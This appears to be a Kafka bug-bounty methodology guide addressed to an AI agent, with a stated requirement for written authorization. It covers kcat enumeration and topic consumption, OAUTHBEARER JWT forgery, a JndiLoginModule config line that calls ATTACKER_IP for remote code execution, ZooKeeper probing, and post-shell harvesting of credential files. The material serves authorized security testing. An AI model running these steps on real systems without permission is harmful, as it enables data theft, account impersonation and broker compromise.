---
technology: "Apache Kafka"
kind: bug-bounty-methodology
audience: ai-agent
version: 1.1
source: "field-grounded THIN (2 evidence files, fingerprint/adjacent-tier; see internal coverage ledger) + upstream-verified: kcat README (rename history, -L/-P/-C usage, -X config), IANA port registry (9092/tcp), Apache Kafka security docs (listeners/SASL), Kafka 4.0 ZooKeeper removal timelines, 2026-11-12 — every attack step below is upstream-derived; no field chain exists yet. Enrichment 2026-12-02: added triage table, OAUTHBEARER JWT-bypass and IncrementalAlterConfigs file-read techniques, config VULNERABLE/SECURE pairs, noise/scope discipline, verified CVE table, coverage closeout, References — grounded in the official Apache Kafka CVE list, Confluent/SentinelOne/GitLab advisories, ZooKeeper Administrator's Guide, and the kcat man page (URLs in References)"
provenance: "corpus-grounded: 3 contributing writeups (internal coverage ledger, gate documented in header); upstream CVEs verified against primary sources during enrichment; basis of this page summarized from the unit ledger. Enrichment 2026-12-02 consulted: Apache Kafka CVE list (kafka.apache.org/cve-list), Apache Kafka security docs, Confluent CONFSA-2025-04, SentinelOne/GitLab/Red Hat advisory mirrors, oss-security CVE-2024-56128 / CVE-2023-25194 posts, ZooKeeper 3.5+ Administrator's Guide (4lw whitelist), kcat man/README. No field chain added; still fingerprint-tier evidence."
last-refresh: 2026-12-02
---

Companion page: [[kafka|Kafka overview]] — what the technology is and where you will meet it. Tool reference notes live in the separate tools vault; Appendix A names the relevant tools in prose.

# Kafka Bug Bounty Methodology

**Scope:** Apache Kafka brokers (9092/tcp), legacy ZooKeeper co-services (2181/tcp), and the client-config surfaces (JAAS, properties files) reachable in an estate. **Out of scope:** Kafka Streams/Connect application bugs, managed-service control planes (report via the cloud program). Connect-specific CVEs are noted only as adjacency where they teach a broker-reachable technique.

**Authorization:** presumes written permission. **DESTRUCTIVE** flags produce operations and anything touching consumer-group offsets on production — injected events flow into real downstream services; offset resets can reprocess or skip data. Enumerate before you consume, sample rather than dump, and never produce outside an explicitly permitted window.

**Honest-evidence note:** the evidence is fingerprint-tier only (a 9092 port table; a ZooKeeper log viewer). The workflow below is upstream-standard (kcat/Kafka docs); expected outputs are documented behavior, not field-observed. Where a step cites a CVE, the version gate and behavior are verified against the Apache CVE list and vendor advisories (References) — treat them as techniques, not trivia.

## Where the money is (triage priority)

Rank what you touch by payout-per-request. On a Kafka estate the ceiling is almost always "anonymous client reads every topic", and the floor is "docs/version noise". Work the table top-down.

| Priority | Class | Typical Kafka shape | Typical severity |
|---|---|---|---|
| 1 | Unauthenticated data plane | PLAINTEXT listener, no authorizer — `kcat -L` succeeds with no credentials, every topic readable | High–Critical |
| 2 | OAUTHBEARER JWT-validation bypass | Default validator skips signature/issuer/audience — forge a token and authenticate as any principal (CVE-2026-33557 family, 2026) | Critical |
| 3 | Secrets-in-topics | Credentials, tokens, PII, internal hostnames inside event payloads on a readable topic | High–Critical |
| 4 | Broker file/env read via config | Authenticated low-grant principal reads broker files/env through `IncrementalAlterConfigs` (CVE-2026-112375, 2026) | High |
| 5 | SASL JAAS login-module RCE | `JndiLoginModule`/`LdapLoginModule` injected via `AlterConfigs` → JNDI/LDAP deserialization on the broker (CVE-2025-27818/27819) | Critical |
| 6 | Over-broad / missing ACLs with auth on | Authenticated but any principal can produce/consume any topic; `allow.everyone.if.no.acl.found=true` | High |
| 7 | SCRAM credential attacks | Offline crack of SCRAM verifiers from ZK/metadata; replay on a plaintext channel (CVE-2024-56128) | High |
| 8 | ZooKeeper adjacency (pre-4.0) | Unauthenticated znode read (brokers, configs, ACLs) and, on misconfig, write | Medium–High |
| 9 | Plaintext on the wire | `SASL_PLAINTEXT` or PLAINTEXT inter-broker — authenticated but readable on-path | Medium |
| 10 | Broker DoS (OOM) | Single crafted request drives `OutOfMemoryError` (CVE-2026-111115/114349) — gated, demonstrate don't flood | Medium |
| 11 | Config/secret leakage in repos/CI | JAAS files, `client.properties`, `KAFKA_*` env with bootstrap credentials | Medium–High |

Phases 1–2 build the map; Phases 3–4 are where the payouts are; Phases 5–7 round out coverage. The single most productive sentence on a Kafka target: **a reachable listener without an authorizer is an unauthenticated database — authentication is bolted on per-listener, and the internal listener is the one left open.**

## Decision tree (one screen)

1. 9092/tcp open, nmap says `XmlIpcRegSvc?`/unknown → Phase 1 (client fingerprint; the label is an IANA registrant, not Kafka).
2. Anonymous metadata works → Phase 2 (enumerate) → Phase 3 (consume sample) → report data exposure.
3. SASL handshake required → Phase 4 (credential hunt + listener/auth-bypass analysis) → Phase 3 with auth.
4. 2181/tcp present → Phase 5 (ZooKeeper adjacency) in parallel.
5. Host shell obtained → Phase 6 (server.properties/JAAS harvest).

## Phase 1 — Fingerprinting (banners lie; clients don't)

**Preconditions:** a reachable TCP port (9092 is the IANA/Kafka default, but operators move it — trust the protocol, not the number). No credentials needed to attempt metadata.

```bash
nmap -p9092,2181 -sV 198.51.100.10        # expect 'XmlIpcRegSvc?' or tcpwrapped — Kafka is binary, banner-less
kcat -b 198.51.100.10:9092 -L             # metadata list: brokers, topics, partitions
```

**Expected output (anonymous success — the fingerprint AND the finding):**

```
Metadata for all topics (from broker 1: 198.51.100.10:9092/1):
 3 brokers:
  broker 1 at 198.51.100.10:9092
  ...
 7 topics:
  topic "payments" with 6 partitions:
  topic "auth-events" with 3 partitions:
  ...
```

Upstream facts: 9092/tcp's IANA registrant is `XmlIpcRegSvc` ("Xml-Ipc Server Reg", 2006) — **unrelated to Kafka**; nmap's label is noise (observed: exactly this line appears in a real port table). Kafka's own protocol has no banner: a successful `kcat -L` (metadata list mode, upstream README) IS the fingerprint. A TCP connect that immediately closes tells you auth-on or not-Kafka — the `-L` attempt disambiguates.

**Decision point — read the three outcomes of `kcat -L`:**
- **Topic list returns** → PLAINTEXT listener, no auth challenge: go straight to Phase 2/3, this is already a finding.
- **Connection succeeds then the request errors / times out on metadata** → a SASL or SSL listener is answering; the handshake is required → Phase 4.
- **Immediate RST / connection refused** → wrong port, firewalled, or not Kafka; re-check the port and `--ssl` variants (`-X security.protocol=SSL`).

**Evidence to capture:** the raw `kcat -L` output (broker list + topic inventory) and the timestamp. That single block is your "unauthenticated metadata" proof and your diff baseline for later visits. Do **not** proceed to consume yet — metadata enumeration comes first.

## Phase 2 — Enumeration (metadata)

**Preconditions:** Phase 1 returned a topic list (anonymous) or you hold credentials from Phase 4. Enumeration is read-only metadata — the lowest-risk productive step.

```bash
kcat -b 198.51.100.10:9092 -L                       # cluster + topics + partitions
kcat -b 198.51.100.10:9092 -L -t 'payments*'       # per-topic detail
# JVM-native equivalents from a distribution checkout:
kafka-topics.sh --bootstrap-server 198.51.100.10:9092 --list
kafka-topics.sh --bootstrap-server 198.51.100.10:9092 --describe --topic payments
kafka-consumer-groups.sh --bootstrap-server 198.51.100.10:9092 --list        # consumer groups = live consumers
kafka-acls.sh --bootstrap-server 198.51.100.10:9092 --list                   # ACL posture (if an authorizer is set)
```

Anonymous success = PLAINTEXT listener without ACL enforcement (the default-est misconfiguration). Read topic names as an architecture map: `auth.*`, `payments`, `audit.*`, `user-events` rank the next phase. Kafka's own CLI (`kafka-topics.sh --bootstrap-server ... --list`) does the same from a distribution checkout; kcat is the non-JVM equivalent (upstream: "netcat for Kafka").

**Decision point — what the ACL list tells you:**
- `kafka-acls.sh --list` returns **nothing / errors "no authorizer configured"** → there is no authorizer at all; every principal (including anonymous) is permitted everything. The strongest posture finding.
- ACLs are listed but your principal (or anonymous `User:ANONYMOUS`) appears in broad `ALLOW` entries, or `allow.everyone.if.no.acl.found=true` is set → authenticated-but-over-broad (triage 6).
- ACLs exist and deny you → auth is enforced; pivot to Phase 4.

**Evidence to capture:** topic inventory, consumer-group list (names often encode service identities), and the ACL listing or the "no authorizer" error. Together they are the posture statement — the difference between "informational" and "critical" in the report.

## Phase 3 — Data access (consume; produce only when authorized)

**Preconditions:** a readable topic from Phase 2. Consuming reads real production data — sample, never dump.

```bash
# sample the tail of a topic (bounded, non-destructive):
kcat -b 198.51.100.10:9092 -t payments -o end -e -c 20
# or: consume from beginning, limited count
kcat -b 198.51.100.10:9092 -t payments -o beginning -e -c 100
# balanced consumer-group read (>=0.9 brokers):
kcat -b 198.51.100.10:9092 -G examplegroup payments

# DESTRUCTIVE — produce an event (only under explicit authorization):
echo '{"type":"probe","src":"pentest"}' | kcat -P -b 198.51.100.10:9092 -t test-topic -p 0
```

Leak patterns to look for in the stream: raw credentials in event payloads (services emit them embarrassingly often), tokens/session ids, PII fields, and internal hostnames/stack traces. `-o end -e -c N` keeps you in the present tail (least intrusive); `-o beginning` reprocesses history (heavier — bound it). `-e` exits at end-of-partition so you never hang on a live topic; `-c N` caps the message count so a "sample" cannot become a dump. Reporting: sample messages + topic inventory + retention window = the exposure statement.

**Decision point — graded on what the sample contains:** a topic of opaque internal events is Medium (exposure of internal architecture); a topic carrying credentials, tokens, or PII is High–Critical. Pull the retention (`kafka-topics.sh --describe` shows `retention.ms`) — "how long the exposure burns" is part of severity.

**Evidence to capture:** 1–3 redacted sample messages (enough to prove the field shapes, never a bulk export), the `-L` topic line, and the retention config. Redact secret *values*; keep the *keys* that prove the leak class.

## Noise and scope discipline (what NOT to do at volume)

Kafka makes irreversible actions one flag away from benign ones. The discipline below separates a clean report from an incident:

- **Never `-o beginning` without `-c`.** An unbounded consume on a multi-terabyte topic is a self-inflicted data exfiltration and a bandwidth event. Sample the tail first; bound every historical read.
- **Never produce (`-P`) outside an explicit, monitored window.** Injected events flow into real downstream consumers that trust their input — a "probe" message can trigger payments, emails, or state changes. Produce is state-changing and gated.
- **Never reset offsets** (`kafka-consumer-groups.sh --reset-offsets --execute`). On a shared group it reprocesses or skips production data for the real service. Use `--dry-run` only, and only with proven, permitted ownership of the group.
- **Never delete or alter topics/configs to "test write access."** Demonstrate the *capability* (a `--dry-run`, or a describe proving your principal holds `ALTER`) rather than executing it.
- **DoS CVEs are demonstrate-once, never flood.** The 2026 OOM bugs (Phase 7 table) crash a broker with a single crafted request — proving the code path is reachable (one request, watched) is the finding; repeating it is an outage you caused.
- **No internal port-scanning via SSRF primitives** (CVE-2025-27817 class) beyond a single in-scope canary. One request that proves `file://`/internal reachability is the PoC.

## Phase 4 — SASL/listener analysis when auth is on

**Preconditions:** Phase 1 showed a handshake is required. Goal: identify the mechanism, hunt credentials, and test the auth layer itself — the 2026 OAUTHBEARER advisories mean "auth is on" no longer means "auth works".

Upstream-verified model: each listener maps to a security protocol via `listener.security.protocol.map` — `PLAINTEXT`, `SSL`, `SASL_PLAINTEXT`, `SASL_SSL`; SASL mechanisms: `GSSAPI` (Kerberos), `PLAIN`, `SCRAM-SHA-256/512`, `OAUTHBEARER`; inter-broker protocol **defaults to PLAINTEXT**.

```bash
# client-side SASL via librdkafka properties (kcat -X passes any librdkafka config, upstream README):
kcat -b 198.51.100.10:9092 -L \
  -X security.protocol=SASL_PLAINTEXT -X sasl.mechanisms=PLAIN \
  -X sasl.username='alice' -X sasl.password='alice-secret'
```

Credential sources for the hunt: `kafka_server_jaas.conf` / `client.properties` in repos and CI (upstream docs show the `user_<name>="secret"` JAAS shape — static, plaintext, harvestable), SCCM-style deploy shares, container env vars (`KAFKA_*`), and schemas in Schema Registry. Mechanism risk read: PLAIN = static secrets on disk; SCRAM = offline-crackable verifiers in ZK/broker storage; GSSAPI = ticket-side attacks ([[kerberos]]). Note `SASL_PLAINTEXT` authenticates but does not encrypt — on-path you still read the stream.

### 4.1 OAUTHBEARER JWT-validation bypass (2026 — the live technique)

The highest-value current-year class. Kafka's default OAUTHBEARER validator historically trusted JWTs it never cryptographically checked. Verified gates (Apache CVE list):

- **CVE-2026-33557** (affected 4.1.0–4.1.1; fixed 4.1.2, 4.2.0): the default `DefaultJwtValidator` accepts a token **without verifying signature, issuer, or audience** — forge a JWT asserting any `sub`/principal and authenticate as it.
- **CVE-2026-110985** (affected 4.1.0–4.1.2, 4.2.0–4.2.1, 4.3.0; fixed 4.2.2, 4.3.1, 4.4.0): the 33557 fix restored signature verification **only when `sasl.oauthbearer.jwks.endpoint.url` is set** — a broker with OAUTHBEARER on but no JWKS URL still skips the signature check.
- **CVE-2026-110952** (affected 3.1.0–4.3.2; fixed 4.4.0): issuer/audience are validated **only if `sasl.oauthbearer.expected.issuer`/`.expected.audience` are configured** — both default unset, so a signed-but-foreign token passes.

Technique: craft an unsigned (or self-signed) JWT whose claims name a privileged principal, present it over OAUTHBEARER, and watch for a successful handshake. Any accepted-but-unverified token is a critical authentication bypass.

```python
# VULNERABLE — broker trusts the token's claims with no crypto check (default pre-fix)
# sasl.oauthbearer.jwt.validator.class = org.apache.kafka.common.security.oauthbearer.DefaultJwtValidator
# (no sasl.oauthbearer.jwks.endpoint.url, no expected.issuer, no expected.audience)
#   -> a forged {"sub":"admin","scope":"..."} JWT authenticates as admin

# SECURE — broker-side validator with a JWKS source and pinned issuer/audience
# sasl.oauthbearer.jwt.validator.class = org.apache.kafka.common.security.oauthbearer.BrokerJwtValidator
# sasl.oauthbearer.jwks.endpoint.url   = https://auth.example.com/.well-known/jwks.json
# sasl.oauthbearer.expected.issuer     = https://auth.example.com
# sasl.oauthbearer.expected.audience   = kafka.example.com
#   -> signature, issuer and audience are all enforced
```

**Evidence to capture:** the forged token (header + claims, redacted secret), the successful `-L`/produce under it, and the broker version string if you can read it (`kafka-broker-api-versions.sh` or a config leak). The version gate is the report's backbone — tie the accepted token to the specific CVE.

### 4.2 Config-driven RCE and file read (AlterConfigs surface)

Where a principal can alter broker/cluster configs, two classes turn config writes into code and file access:

- **JAAS login-module injection (CVE-2025-27819 `JndiLoginModule`, CVE-2025-27818 `LdapLoginModule`; broker, fixed 3.9.1/4.0.0; the original Connect-only form is CVE-2023-25194, fixed 3.4.0).** Setting a SASL JAAS config that names `JndiLoginModule`/`LdapLoginModule` makes the broker perform a JNDI/LDAP lookup against an attacker server and deserialize the response — RCE when gadgets are on the classpath. Requires `AlterConfigs` on the cluster resource. Mitigation is the `org.apache.kafka.disallowed.login.modules` system property (these modules are disallowed by default on patched builds).
- **Broker file/env read via `IncrementalAlterConfigs` (CVE-2026-112375; broker; fixed 4.2.2, 4.3.2, 4.4.0).** An authenticated principal **with no grants** can coerce the broker into reading broker-local files or environment variables through config resolution — a config-provider read primitive on the broker itself (sibling to the client-side CVE-2024-31141 ConfigProvider read and CVE-2025-27817 `file://` SSRF).

```python
# VULNERABLE — config write reaches a login module / file provider on the broker
#   sasl.jaas.config = com.sun.security.auth.module.JndiLoginModule required
#                      user.provider.url="ldap://ATTACKER_IP:1389/obj";
#   -> broker does an LDAP fetch + deserialize = RCE primitive

# SECURE — dangerous modules disallowed, config writes authorized + validated
#   org.apache.kafka.disallowed.login.modules =
#       com.sun.security.auth.module.JndiLoginModule,com.sun.security.auth.module.LdapLoginModule
#   + ACLs restrict ALTER on the cluster resource to operators only
```

**Evidence to capture:** proof your principal can call `IncrementalAlterConfigs`/`AlterConfigs` (a `--dry-run` describe of your own grants), plus the broker version. For the JNDI class, a single canary callback to an in-scope collaborator (never a live gadget chain) proves reachability — do **not** fire a deserialization payload on a production broker.

### 4.3 SCRAM credential attacks

SCRAM stores salted verifiers (in ZooKeeper pre-4.0, in the metadata log under KRaft). Two angles:

- **Offline crack.** If you can read the SCRAM verifier (unauthenticated ZooKeeper, a metadata leak, or a config dump), the iteration count and salt let you dictionary-attack weak passwords offline — no broker traffic.
- **Replay on plaintext (CVE-2024-56128; fixed 3.7.2/3.8.1/3.9.0).** The pre-fix SCRAM handler skipped the RFC 5802 server-nonce check, so a captured SCRAM exchange on a **plaintext** channel can be replayed to impersonate the client. Only matters without TLS — SCRAM-over-TLS is unaffected. On-path capture of a `SASL_PLAINTEXT` SCRAM handshake is the precondition.

**Evidence to capture:** the verifier source (path/znode) for an offline crack, or the captured handshake frames for the replay — with the channel proven plaintext.

## Phase 5 — ZooKeeper adjacency (2181/tcp)

**Preconditions:** 2181 reachable; the estate is pre-4.0 (ZooKeeper removed in Kafka 4.0 — upstream-verified). A 2181 beside 9092 is your dating tool: it means an old cluster with a ZK admin surface.

```bash
echo stat | nc 198.51.100.10 2181       # cheap liveness probe (often the only allowed 4lw)
echo dump | nc 198.51.100.10 2181       # 'dump' 4lw command: brokers + consumers (on open servers)
zkCli.sh -server 198.51.100.10:2181     # interactive; default installs accept unauthenticated sessions
# then: ls /brokers/ids ; ls /config/topics ; ls /kafka-acl (ACL znodes) ; ls /consumers
```

Unauthenticated ZK leaks broker membership, topic configs, and ACL state — and on misconfigured nodes allows config *writes* (DESTRUCTIVE). The four-letter-word commands (`dump`, `stat`, `ruok`) are the cheap probe; adjacent evidence shows the same class leaking through an internal log-viewer app when 2181 itself is firewalled.

**Decision point — the 4lw whitelist changes expectations (verified, ZooKeeper 3.5.3+):** since 3.5.3 the `4lw.commands.whitelist` default contains **only `srvr`** (what `zkServer.sh` needs); `dump`/`stat`/`ruok` return `"<cmd> is not executed because it is not in the whitelist"` unless an operator opened them (or set `*`). So:
- `echo dump` **blocked** but `zkCli.sh` connects and `ls /` works → 4lw is locked down but the *client port* is still unauthenticated: enumerate via `zkCli.sh`, which is the real finding.
- `echo dump` **returns data** → an old (pre-3.5.3) or deliberately `*`-whitelisted node: both the 4lw surface and likely the client port are open.
- Both blocked and `zkCli.sh` is refused/authenticated → ZK auth is on; note it and move on.

**Evidence to capture:** the `zkCli.sh` znode listing (`/brokers/ids`, `/config`, `/kafka-acl`) or the `dump` output. **Never modify znodes in validation** — reading proves the exposure; writing is an outage.

## Phase 6 — Post-shell config harvest (any Kafka-adjacent host)

**Preconditions:** shell on a broker or client host. `server.properties` answers the whole auth story in one file.

```bash
grep -rE 'listeners|advertised|security.protocol|sasl' /etc/kafka /opt/kafka*/config 2>/dev/null
cat /etc/kafka/kafka_server_jaas.conf /etc/kafka/server.properties
find / -name 'client.properties' -o -name '*jaas*' 2>/dev/null    # consumer/producer creds
```

`server.properties` answers the whole auth story in one file: `listeners=`, `listener.security.protocol.map=`, `sasl.enabled.mechanisms=`, plus JAAS paths. These configs also decide whether your Phase 2/3 results were the intended posture or an oversight — the difference between "informational" and "critical" in the report.

**The one-file posture read (VULNERABLE/SECURE):**

```python
# VULNERABLE — open internal listener, no authorizer, everyone allowed
#   listeners=PLAINTEXT://0.0.0.0:9092
#   listener.security.protocol.map=PLAINTEXT:PLAINTEXT
#   (no authorizer.class.name set)            -> no ACL enforcement at all
#   allow.everyone.if.no.acl.found=true       -> even with an authorizer, open resources are world-open

# SECURE — SASL_SSL listeners, authorizer on, fail-closed ACLs
#   listeners=SASL_SSL://0.0.0.0:9092
#   listener.security.protocol.map=SASL_SSL:SASL_SSL
#   authorizer.class.name=org.apache.kafka.metadata.authorizer.StandardAuthorizer
#   allow.everyone.if.no.acl.found=false      -> default; deny unless an ACL grants
#   super.users=User:kafka-admin              -> narrow, named
```

Verified constants: `allow.everyone.if.no.acl.found` defaults to **false**, but with **no `authorizer.class.name` configured there is no authorization layer at all** — every authenticated (or anonymous) principal is permitted. Inter-broker protocol defaults to **PLAINTEXT**. These three facts explain most "auth looked on but wasn't" findings.

**Evidence to capture:** the exact `listeners`/`listener.security.protocol.map`/`authorizer.class.name` lines and any JAAS `user_<name>="..."` entries (redact the secrets, keep the keys). This file is what upgrades a Phase 2 anonymous-read from "maybe intended" to "confirmed misconfiguration".

## Phase 7 — Defense and validation notes

- **Unauth data-plane finding:** `kcat -L` output + sampled messages from one sensitive topic; note retention (how long the exposure burns).
- **Credential finding:** the config file line (path + key) + proof of a working authenticated `-L`.
- **OAUTHBEARER bypass finding:** the forged token + successful handshake + broker version tying it to the CVE (4.1).
- **ZK finding:** the `dump` output or znode listing; never modify znodes in validation.
- **Detection telemetry defenders should have (note and avoid):** unknown-client metadata requests, consumer-group joins from new IPs, produce bursts, 2181 sessions from non-broker hosts, 4lw command usage, `AlterConfigs`/`IncrementalAlterConfigs` from non-operator principals, and OAUTHBEARER handshakes with tokens lacking a verifiable signature.
- **Hardening for the report:** per-listener `SASL_SSL`, no PLAINTEXT listener on shared networks (and never as inter-broker default), SCRAM/OAUTHBEARER over static PLAIN users, ACLs per topic with least privilege, network-segment 9092/2181, ZK auth + 4lw whitelist (or KRaft migration to retire ZK), secret scanning for `client.properties`/JAAS in repos, `org.apache.kafka.disallowed.login.modules` set, OAUTHBEARER configured with a JWKS endpoint + pinned issuer/audience, and patched brokers (the 2026 OAUTHBEARER and OOM cluster below).

## CVE quick table (verified against the Apache Kafka CVE list)

Weighted to current-year, broker/client-reachable advisories — the ones that define a live technique. Connect-only rows appear once as adjacency. Confirm fixed versions against the Apache CVE list before you report (sources sometimes disagree by a point release).

| CVE | Component | Problem (attacker view) | Affected → Fixed |
|---|---|---|---|
| CVE-2026-33557 | Broker (OAUTHBEARER) | Default JWT validator skips signature/issuer/audience — forge a token, authenticate as any principal | 4.1.0–4.1.1 → 4.1.2, 4.2.0 |
| CVE-2026-110985 | Broker (OAUTHBEARER) | Residual of 33557: signature unverified when `jwks.endpoint.url` is unset | 4.1.0–4.1.2, 4.2.0–4.2.1, 4.3.0 → 4.2.2, 4.3.1, 4.4.0 |
| CVE-2026-110952 | Broker (OAUTHBEARER) | Issuer/audience checked only when `expected.issuer`/`.audience` set (both default off) | 3.1.0–4.3.2 → 4.4.0 |
| CVE-2026-112375 | Broker | Authenticated principal with no grants reads broker files/env via `IncrementalAlterConfigs` | 3.2.0–4.3.1 → 4.2.2, 4.3.2, 4.4.0 |
| CVE-2026-111115 | Broker | Unauthenticated OOM: tagged-field header parsing allocates per declared field | 2.4.0–4.3.1 → 4.2.2, 4.3.2, 4.4.0 (CVSS 7.5) |
| CVE-2026-114349 | Broker | Authed-write OOM: compressed batch decode allocates attacker-declared size; mitigate `max.decompressed.message.bytes` | 0.11.0.0–4.3.1 → 4.2.2, 4.3.2, 4.4.0 |
| CVE-2026-33558 | Clients | `NetworkClient` at DEBUG logs full request/response contents — secrets into logs | 0.11.0–4.0.0 → 3.9.2, 4.0.1, 4.1.0 |
| CVE-2025-27817 | Clients | OAUTHBEARER token/JWKS URL accepts `file://` → arbitrary file read + SSRF where config is untrusted | 3.1.0–3.9.0 → 3.9.1, 4.0.0 |
| CVE-2025-27819 | Broker | `JndiLoginModule` in SASL JAAS via `AlterConfigs` → JNDI RCE/DoS | 2.0.0–3.3.2 → 3.9.1, 4.0.0 |
| CVE-2025-27818 | Broker | `LdapLoginModule` in SASL JAAS → LDAP deserialization RCE | 2.3.0–3.9.0 → 3.9.1, 4.0.0 |
| CVE-2024-56128 | Broker (SCRAM) | Missing server-nonce check — replay a plaintext SCRAM exchange to impersonate a client | 0.10.2.0–3.7.1, 3.8.0 → 3.7.2, 3.8.1, 3.9.0 |
| CVE-2024-31141 | Clients | ConfigProvider plugins read disk files/env when config comes from an untrusted party | 2.3.0–3.7.0 → 3.7.1, 3.8.0 |
| CVE-2024-27309 | Broker | ZK→KRaft migration can drop DENY ACLs — authorization gap during migration | 3.5.0–3.6.1 → 3.6.2 |

One line of older context each: **CVE-2023-25194** (Kafka Connect `JndiLoginModule` JNDI RCE/DoS, fixed 3.4.0) is the Connect-only predecessor of the 2025 broker JAAS CVEs — relevant only if Connect is in scope; **CVE-2022-34917** (unauthenticated broker OOM, fixed 2.8.2/3.0.2/3.1.2/3.2.3) is the original of the 2026 OOM class.

## Coverage closeout — falsifiable claims

Know when you are done, and be able to defend it. Frame coverage as claims you actively tried to *disprove*: a claim you attacked and could not break is evidence; a ticked checklist is not. For each, record the method, the request, the result — and the boundary you did not cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| An anonymous client reaches the data plane | `kcat -L` with no credentials is refused on every listener (Phase 1) |
| A low-privilege or forged principal authenticates | OAUTHBEARER tokens are signature/issuer/audience-checked; no unsigned token is accepted (4.1); broker patched past the 2026 OAUTHBEARER cluster |
| A sensitive topic is readable by an unauthorized principal | every readable topic is ACL-gated and carries no secrets/PII (Phases 2–3) |
| A principal can read broker files/env or reach a login module via config | `AlterConfigs`/`IncrementalAlterConfigs` is ACL-restricted and dangerous login modules are disallowed (4.2); broker patched past CVE-2026-112375 |
| Credentials are crackable or replayable | SCRAM runs over TLS (replay dead), verifiers are not externally readable, PLAIN secrets are not in reachable configs (4.3) |
| Sensitive data crosses a boundary readable on-path | every SASL listener is `SASL_SSL`, inter-broker is not PLAINTEXT, and no plaintext segment carries the stream (Phase 4, 6) |
| ZooKeeper hands over cluster state | 2181 is authenticated or unreachable; `zkCli.sh` cannot list znodes (Phase 5) |
| A single client can crash a broker | the 2026 OOM paths are patched; one crafted request does not move broker heap (Phase 7 table — gated probe only) |

The claim you can rarely close from outside: plaintext-on-the-wire when TLS terminates at a proxy in front of the brokers. Name it as a deployment requirement on the customer, not a property of Kafka.

## Appendix A — Tooling (named in prose)

- **kcat** (formerly kafkacat, renamed Aug 2021 — upstream README) — non-JVM producer/consumer/metadata client: `-b` bootstrap, `-L` metadata list, `-t`/`-p` topic/partition, `-P` produce, `-C` consume, `-G` balanced group, `-o` offsets (`beginning`/`end`/numeric; negative counts from end), `-e` exit at end-of-partition, `-c` message cap, `-X property=value` for any librdkafka config (SASL/SSL), `-F` to read properties from a file. `kcat -X list` prints the builtin features (confirm `sasl_ssl` and the SCRAM mechanisms are compiled in before relying on them).
- **Apache Kafka CLI scripts** — `kafka-topics.sh`, `kafka-console-producer.sh`, `kafka-console-consumer.sh`, `kafka-consumer-groups.sh`, `kafka-acls.sh`, `kafka-configs.sh`, `kafka-broker-api-versions.sh` with `--bootstrap-server` — the JVM-native equivalents shipped in every distribution; `kafka-acls.sh --list` and `kafka-configs.sh --describe` read posture, `kafka-broker-api-versions.sh` helps pin the version for CVE matching.
- **zkCli.sh** (ZooKeeper) — interactive znode access; four-letter commands (`dump`, `stat`) over nc for cheap probes, subject to the 3.5.3+ `4lw.commands.whitelist` (default `srvr` only).
- **nmap** — port truth for 9092/2181 despite misleading `XmlIpcRegSvc` service labels (verified IANA fact).
- References: kcat README/man, Apache Kafka security documentation and CVE list, ZooKeeper Administrator's Guide, Confluent/Conduktor KRaft timelines (all upstream-verified for this page).

## Appendix B — Quick reference

```bash
# fingerprint + metadata (auth probe in one)
kcat -b 198.51.100.10:9092 -L
# sample tail of a topic
kcat -b 198.51.100.10:9092 -t payments -o end -e -c 20
# SASL client
kcat -b 198.51.100.10:9092 -L -X security.protocol=SASL_PLAINTEXT -X sasl.mechanisms=PLAIN \
  -X sasl.username=alice -X sasl.password=alice-secret
# posture: ACLs + configs (JVM CLI)
kafka-acls.sh --bootstrap-server 198.51.100.10:9092 --list
kafka-broker-api-versions.sh --bootstrap-server 198.51.100.10:9092   # version for CVE matching
# zookeeper adjacency
echo stat | nc 198.51.100.10 2181 ; zkCli.sh -server 198.51.100.10:2181
# post-shell
grep -rE 'listeners=|security.protocol|sasl' /etc/kafka /opt/kafka*/config
```

## References

- Apache Kafka — CVE list (authoritative affected/fixed version ranges for every CVE above) — https://kafka.apache.org/cve-list
- Apache Kafka — Security documentation (listeners, `listener.security.protocol.map`, SASL mechanisms, authorizer, inter-broker PLAINTEXT default) — https://kafka.apache.org/documentation/#security
- Confluent — CONFSA-2025-04 / CVE-2025-27817 (client OAUTHBEARER `file://` SSRF + arbitrary file read; `org.apache.kafka.sasl.oauthbearer.allowed.urls` allow-list) — https://support.confluent.io/hc/en-us/articles/39740309244180
- GitLab advisory — CVE-2025-27817 (kafka-clients affected 3.1.0–3.9.0, fixed 3.9.1/4.0.0) — https://advisories.gitlab.com/maven/org.apache.kafka/kafka-clients/CVE-2025-27817/
- GitLab advisory — CVE-2026-33557 (OAUTHBEARER default validator skips JWT checks; `BrokerJwtValidator` mitigation) — https://advisories.gitlab.com/maven/org.apache.kafka/kafka-clients/CVE-2026-33557/
- oss-security — CVE-2023-25194 (Kafka Connect SASL JAAS `JndiLoginModule` JNDI RCE/DoS, fixed 3.4.0) — https://www.openwall.com/lists/oss-security/2023/02/07/5
- oss-security — CVE-2024-56128 (SCRAM replay without encryption; missing RFC 5802 server-nonce check) — https://www.openwall.com/lists/oss-security/2024/12/18/3
- Red Hat — CVE-2024-56128 (CVSS vector, scope: plaintext channels only) — https://access.redhat.com/security/cve/cve-2024-56128
- ZooKeeper — Administrator's Guide 3.5+ (`4lw.commands.whitelist` default `srvr`; wildcard `*`) — https://zookeeper.apache.org/doc/r3.9.3/zookeeperAdmin.html
- kcat — man page / upstream README (modes `-L`/`-C`/`-P`/`-G`, `-o`/`-e`/`-c`, `-X`/`-F`) — https://github.com/edenhill/kcat